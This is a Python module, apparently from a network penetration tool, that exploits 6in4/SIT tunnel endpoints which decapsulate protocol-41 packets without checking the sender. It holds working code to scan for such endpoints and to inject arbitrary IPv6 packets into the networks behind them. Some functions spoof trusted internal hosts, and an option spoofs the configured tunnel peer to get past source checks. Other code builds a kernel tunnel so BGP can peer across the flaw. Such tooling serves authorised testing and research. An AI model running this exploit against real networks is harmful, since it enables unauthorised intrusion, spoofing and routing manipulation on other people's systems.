"""6in4 / SIT tunnel-injection reconnaissance.

6in4 (RFC 4213's configured-tunnel model, the Linux ``sit`` driver) encapsulates
an inner **IPv6** packet directly inside an outer IPv4 packet -- no shim header,
no key, just **IP protocol 41**. A tunnel endpoint that receives such a packet
strips the outer IPv4 header and routes the inner IPv6 packet onward. The weakness
-- CVE-2025-23018, the IPv6-inner member of the same CERT/CC family as the GRE
(VU#199397) and IP-in-IP flaws -- is that many endpoints decapsulate **any** proto-41
packet addressed to them without checking that the outer source IP is their
configured tunnel peer. So a host with mere IP reachability to such an endpoint can
wrap an inner IPv6 packet of its choosing in an outer IPv4 header, send it to the
endpoint, and have it injected into the IPv6 network **behind** the endpoint.

This is the IPv6-inner sibling of the IP-in-IP track (``protocols.ipip``): same
decapsulate-and-route primitive and the same ``IP(proto=N)/inner`` shape on the
wire, with an IPv6 inner packet and ICMPv6 instead of IPv4/ICMP. On Linux the
catch-all fallback device is ``sit0`` (the 6in4 analogue of IP-in-IP's ``tunl0``).

``scan()`` proves an endpoint decapsulates unvalidated 6in4 by sending a proto-41
packet whose inner IPv6 source is our own (reachable) address and watching for the
ICMPv6 echo reply to come back **un-encapsulated** -- the signature of
decapsulate-and-route. This needs IPv6 reachability from the endpoint's interior
back to the attacker's inner source (e.g. a dual-stack underlay), exactly the
property a 6in4 broker already provides. Keep it to a single authorised target.

The routing follow-through (a kernel ``sit`` netdev for peering IPv6 BGP/OSPFv3
over the decap, the 6in4 analogue of ``--ipip-connect``) is deliberately left for
a later phase -- it is an IPv6 control-plane lift on top of this scan+inject base.
"""

from scapy.all import (
    IP, IPv6, ICMPv6EchoRequest, ICMPv6EchoReply,
    AsyncSniffer, conf, get_if_addr, get_if_addr6, L3RawSocket,
)

try:
    from scapy.all import in6_getifaddr
except Exception:  # pragma: no cover - older scapy layouts
    in6_getifaddr = None

import ipaddress
import random
import subprocess
import time as _time

import sys
sys.path.append("..")

# IP protocol number for IPv6-in-IPv4 (6in4) encapsulation (RFC 4213 / SIT).
SIT_PROTO = 41


def encapsulate(target_ip, inner_pkt, ttl=64, outer_src=None):
    """Wrap an inner IPv6 packet in an outer IPv4 header addressed to ``target_ip``.

    ``inner_pkt`` is a scapy packet starting at the IPv6 layer. 6in4 has no shim
    header: the outer IPv4 header (``proto`` 41) is followed immediately by the
    inner IPv6 packet. Returns the full outer/inner packet, ready to ``send()``.

    ``outer_src`` spoofs the outer IPv4 source. Endpoints that validate the
    tunnel source (e.g. RouterOS, which decapsulates only from the configured
    peer) ignore 6in4 from anyone else; setting ``outer_src`` to the configured
    peer's address defeats that while the inner IPv6 source still routes the
    reply back to us. Left unset, the kernel uses the interface address.
    """
    outer = IP(dst=target_ip, ttl=ttl, proto=SIT_PROTO)
    if outer_src is not None:
        outer.src = outer_src
    return outer / inner_pkt


def build_icmpv6_probe(target_ip, inner_src, inner_dst, ident=None, seq=0,
                       outer_src=None):
    """Craft a 6in4-encapsulated ICMPv6 echo request for scanning ``target_ip``.

    The inner packet is ``IPv6(src=inner_src, dst=inner_dst)/ICMPv6EchoRequest``.
    Set ``inner_src`` to an IPv6 address that routes back to you: if the endpoint
    decapsulates and routes the inner packet, ``inner_dst`` answers and the echo
    reply returns to ``inner_src`` as an ordinary (un-encapsulated) IPv6 packet --
    the proof that the endpoint decapsulated unvalidated 6in4.
    """
    if ident is None:
        ident = random.randint(0, 0xFFFF)
    inner = IPv6(src=inner_src, dst=inner_dst) / ICMPv6EchoRequest(id=ident, seq=seq)
    pkt = encapsulate(target_ip, inner, outer_src=outer_src)
    return pkt, ident


def parse_echo_reply(packet, inner_src, inner_dst=None, ident=None):
    """Return reply intel if ``packet`` is an ICMPv6 echo reply to our probe, else None.

    A decapsulated-and-routed probe comes back as a plain ICMPv6 echo reply
    addressed to ``inner_src`` (our probe's inner source). We match on that, and
    optionally on the responder ``inner_dst`` and the ICMPv6 ``id`` so a probe's
    reply can't be confused with unrelated traffic. Returns a dict with the
    responder IPv6 and the echo id/seq.
    """
    if not packet.haslayer(IPv6) or not packet.haslayer(ICMPv6EchoReply):
        return None
    ip6 = packet[IPv6]
    echo = packet[ICMPv6EchoReply]
    if ip6.dst != inner_src:
        return None
    if inner_dst is not None and ip6.src != inner_dst:
        return None
    if ident is not None and getattr(echo, 'id', None) != ident:
        return None
    return {'responder': ip6.src, 'id': getattr(echo, 'id', None),
            'seq': getattr(echo, 'seq', None)}


def inner_probe_targets(overlay_cidr):
    """Pick inner ICMPv6 target(s) for a suspected IPv6 network behind the endpoint.

    Given the IPv6 subnet you expect behind the endpoint, probe the address most
    likely to answer -- the subnet's first host (``::1``, the typical gateway/SVI).
    For a small prefix also probe the last address. Returns a list of IPv6 strings.
    Does not enumerate a /64 (that would be 2**64 addresses).
    """
    net = ipaddress.ip_network(str(overlay_cidr), strict=False)
    n = net.num_addresses
    if n <= 1:
        return [str(net.network_address)]
    targets = [str(net.network_address + 1)]
    # Only add the top address for small prefixes; never enumerate a large net.
    if 2 < n <= 65536:
        targets.append(str(net.network_address + (n - 2)))
    return targets


def _default_inner_src(iface, inner_src=None):
    """Our reachable IPv6 source for probe replies (a global iface IPv6 unless set)."""
    if inner_src:
        return inner_src
    # Prefer a non-link-local address on the interface.
    if in6_getifaddr is not None:
        try:
            globals_ = [a for (a, scope, ifc) in in6_getifaddr()
                        if ifc == iface and not a.startswith('fe80')]
            if globals_:
                return globals_[0]
        except Exception:
            pass
    try:
        return get_if_addr6(iface)
    except Exception:
        return None


def _send(pkt, iface, count=1):
    """Send an outer-IPv4 packet, letting the kernel route and resolve the next hop.

    The outer header is IPv4 (proto 41), so a kernel raw socket (L3RawSocket) hands
    it to the OS for normal routing and ARP/neighbour resolution -- correct for both
    on-link and routed 6in4 endpoints, and avoids scapy's broadcast-frame fallback.
    """
    sock = L3RawSocket(iface=iface)
    try:
        for _ in range(count):
            sock.send(pkt)
    finally:
        sock.close()


def scan(target_ip, inner_targets, iface, inner_src=None, timeout=2.0,
         progress=None, outer_src=None):
    """Test whether ``target_ip`` decapsulates unvalidated 6in4 and routes inward.

    For each inner IPv6 target send a 6in4-wrapped ICMPv6 echo and listen for the
    reply to return to ``inner_src`` un-encapsulated. Returns a list of hit dicts:
    ``{inner_target, responder, id}``. An empty list means no decapsulation was
    observed (endpoint not vulnerable, probe filtered, or no IPv6 return path).

    ``progress`` is an optional callable(inner_target, hit_or_None).
    """
    src = _default_inner_src(iface, inner_src)
    if not src:
        raise RuntimeError(
            'no IPv6 source address on {} -- set an inner source explicitly '
            '(the probe needs an IPv6 address that routes back to you)'.format(iface))
    # Listen for ICMPv6 echo replies addressed back to our inner source.
    bpf = 'icmp6 and dst host {}'.format(src)
    sniffer = AsyncSniffer(iface=iface, filter=bpf, store=True)
    sniffer.start()
    _time.sleep(0.3)

    sent = []  # (inner_target, ident)
    for inner_dst in inner_targets:
        pkt, ident = build_icmpv6_probe(target_ip, src, inner_dst, outer_src=outer_src)
        _send(pkt, iface, count=2)
        sent.append((inner_dst, ident))

    _time.sleep(timeout)
    captured = sniffer.stop() or []

    hits = []
    seen = set()
    for inner_dst, ident in sent:
        hit = None
        for pkt in captured:
            info = parse_echo_reply(pkt, src, inner_dst=inner_dst, ident=ident)
            if info:
                dedup = (info['responder'], ident)
                if dedup in seen:
                    continue
                seen.add(dedup)
                hit = {'inner_target': inner_dst, 'responder': info['responder'],
                       'id': ident}
                hits.append(hit)
                break
        if progress:
            progress(inner_dst, hit)
    return hits


# ---------------------------------------------------------------------------
# Phase 2 -- injection
#
# Once scan() confirms an endpoint decapsulates unvalidated 6in4, the same flaw
# lets us act *on* the IPv6 network behind it. inject() encapsulates an inner IPv6
# packet of our choosing and sends it to the endpoint, which decapsulates and
# routes it inward. The inner source is ours to set: left as our own address it
# round-trips (a live foothold, captured when --sit-listen is on); set to a
# *trusted internal* IPv6 it spoofs that host onto the segment one-way. Mirrors
# the IP-in-IP inject(), with IPv6 inner packets and ICMPv6.
# ---------------------------------------------------------------------------


def build_icmpv6_inner(inner_src, inner_dst, ident=None, seq=0, payload=b''):
    """Inner ICMPv6 echo request for injection (IPv6(src,dst)/EchoRequest[/payload])."""
    if ident is None:
        ident = random.randint(0, 0xFFFF)
    pkt = IPv6(src=inner_src, dst=inner_dst) / ICMPv6EchoRequest(id=ident, seq=seq)
    if payload:
        pkt = pkt / payload
    return pkt, ident


def inject(target_ip, inner_src, inner_dst, iface, count=3, interval=0.3,
           listen=0.0, progress=None, outer_src=None):
    """Inject a 6in4-encapsulated ICMPv6 echo into the IPv6 network behind ``target_ip``.

    Sends ``count`` encapsulated echo requests ``IPv6(inner_src -> inner_dst)`` to
    the endpoint, ``interval`` seconds apart. ``inner_src`` can be spoofed to a
    trusted internal host (one-way injection) or left as our reachable address.
    If ``listen`` > 0 a sniffer runs for replies to ``inner_src`` and the captured
    responders are returned.

    Returns ``{'sent': n, 'ident': id, 'replies': [{'responder', 'seq'}, ...]}``.
    ``progress`` is an optional callable(seq_index, total).
    """
    _, ident = build_icmpv6_inner(inner_src, inner_dst)  # one ident for the run

    sniffer = None
    if listen and listen > 0:
        bpf = 'icmp6 and dst host {} and src host {}'.format(inner_src, inner_dst)
        sniffer = AsyncSniffer(iface=iface, filter=bpf, store=True)
        sniffer.start()
        _time.sleep(0.3)

    sent = 0
    for seq in range(count):
        inner, _ = build_icmpv6_inner(inner_src, inner_dst, ident=ident, seq=seq)
        pkt = encapsulate(target_ip, inner, outer_src=outer_src)
        _send(pkt, iface, count=1)
        sent += 1
        if progress:
            progress(seq + 1, count)
        if seq + 1 < count:
            _time.sleep(interval)

    replies = []
    if sniffer is not None:
        _time.sleep(max(0.0, float(listen)))
        captured = sniffer.stop() or []
        seen = set()
        for pkt in captured:
            info = parse_echo_reply(pkt, inner_src, inner_dst=inner_dst, ident=ident)
            if info and info['seq'] not in seen:
                seen.add(info['seq'])
                replies.append({'responder': info['responder'], 'seq': info['seq']})

    return {'sent': sent, 'ident': ident, 'replies': replies}


# ---------------------------------------------------------------------------
# Phase 3 -- routing follow-through (kernel 6in4/SIT netdev)
#
# inject() is scapy sending one-shot packets. To let routopsy's existing routing
# engine (FRR) peer *over* the vulnerable endpoint, give the OS a real kernel
# 6in4 tunnel to it and route the internal IPv6 target(s) through that interface.
# Then IPv6 BGP speaks over it with no engine changes -- the 6in4 analogue of
# --ipip-connect and --gre-connect.
#
# The outer header is still IPv4 (proto 41, local<->remote underlay v4); the
# inner packets the engine sends are IPv6. The key difference from --ipip-connect
# is the source we pin on the inner route: the endpoint has no tunnel back to us,
# so a reachable internal speaker's replies return to our **underlay IPv6**
# address UN-encapsulated (off the tunnel netdev). We therefore pin the inner
# route's preferred source to our underlay IPv6 -- the same dual-stack return
# path the scan/inject rely on. TCP-based BGP tolerates the asymmetry (the
# session matches on the 4-tuple regardless of arrival interface); interface-bound
# OSPFv3 multicast is not expected to adjacency across it. So this is a BGP
# follow-through, exactly as in the GRE/IP-in-IP tracks ("BGP yes, OSPF no").
# ---------------------------------------------------------------------------

SIT_IFNAME_DEFAULT = 'ropsit0'


def sit_interface_name(name=None):
    """Netdev name for the kernel 6in4 tunnel (default 'ropsit0', <=15 chars)."""
    return name or SIT_IFNAME_DEFAULT


def build_sit_tunnel_commands(endpoint, local_underlay, local_underlay6=None,
                              inner_cidr=None, routes=None, name=None, ttl=64):
    """Build the ``ip`` argv lists that bring up a kernel 6in4 tunnel to ``endpoint``.

    Returns a list of command argv lists (no shell), in order:
      1. ip tunnel add <name> mode sit local <local_underlay> remote <endpoint>
         ttl <ttl>
      2. ip link set <name> up
      3. ip -6 addr add <inner_cidr> dev <name>          (only if inner_cidr given)
      4. ip -6 route add <route> dev <name> [src <local_underlay6>]  (per route)

    ``local_underlay`` is our underlay **IPv4** (the outer source); ``endpoint`` is
    the vulnerable endpoint's underlay IPv4 (outer destination). ``routes`` are
    internal **IPv6** destinations (e.g. a BGP peer /128) to steer through the
    tunnel so routopsy's engine reaches them via the decap. ``local_underlay6`` is
    our underlay IPv6, pinned as the route's preferred source so the internal
    peer's replies return to an address the endpoint can route back to.
    Pure/string-only for unit testing.
    """
    name = sit_interface_name(name)
    add = ['ip', 'tunnel', 'add', name, 'mode', 'sit',
           'local', str(local_underlay), 'remote', str(endpoint), 'ttl', str(int(ttl))]
    cmds = [add, ['ip', 'link', 'set', name, 'up']]
    if inner_cidr:
        cmds.append(['ip', '-6', 'addr', 'add', str(inner_cidr), 'dev', name])
    for route in (routes or []):
        argv = ['ip', '-6', 'route', 'add', str(route), 'dev', name]
        if local_underlay6:
            argv += ['src', str(local_underlay6)]
        cmds.append(argv)
    return cmds


def build_sit_teardown_command(name=None):
    """Build the ``ip tunnel del`` argv list that removes the kernel 6in4 netdev."""
    return ['ip', 'tunnel', 'del', sit_interface_name(name)]


def bring_up_sit(endpoint, dev, inner_cidr=None, routes=None, name=None,
                 local_underlay=None, local_underlay6=None, runner=None):
    """Create + bring up a kernel 6in4 tunnel to ``endpoint``. Returns its name.

    ``local_underlay`` (IPv4) defaults to ``dev``'s IPv4 address; ``local_underlay6``
    defaults to a global IPv6 on ``dev`` (used to pin the inner route's source).
    Shells out to iproute2 (must run as root). ``runner`` is an injectable
    callable(argv) -> None for tests; defaults to ``subprocess.check_call``. Cleans
    up a half-created interface on failure.
    """
    name = sit_interface_name(name)
    if local_underlay is None:
        local_underlay = get_if_addr(dev)
    if local_underlay6 is None:
        local_underlay6 = _default_inner_src(dev)
    if runner is None:
        runner = lambda argv: subprocess.check_call(argv)
    cmds = build_sit_tunnel_commands(endpoint, local_underlay,
                                     local_underlay6=local_underlay6,
                                     inner_cidr=inner_cidr, routes=routes, name=name)
    try:
        for argv in cmds:
            runner(argv)
    except Exception:
        try:
            runner(build_sit_teardown_command(name))
        except Exception:
            pass
        raise
    return name


def tear_down_sit(name=None, runner=None):
    """Delete the kernel 6in4 netdev by name. Returns True on success, else False."""
    if runner is None:
        runner = lambda argv: subprocess.check_call(argv)
    try:
        runner(build_sit_teardown_command(name))
        return True
    except Exception:
        return False
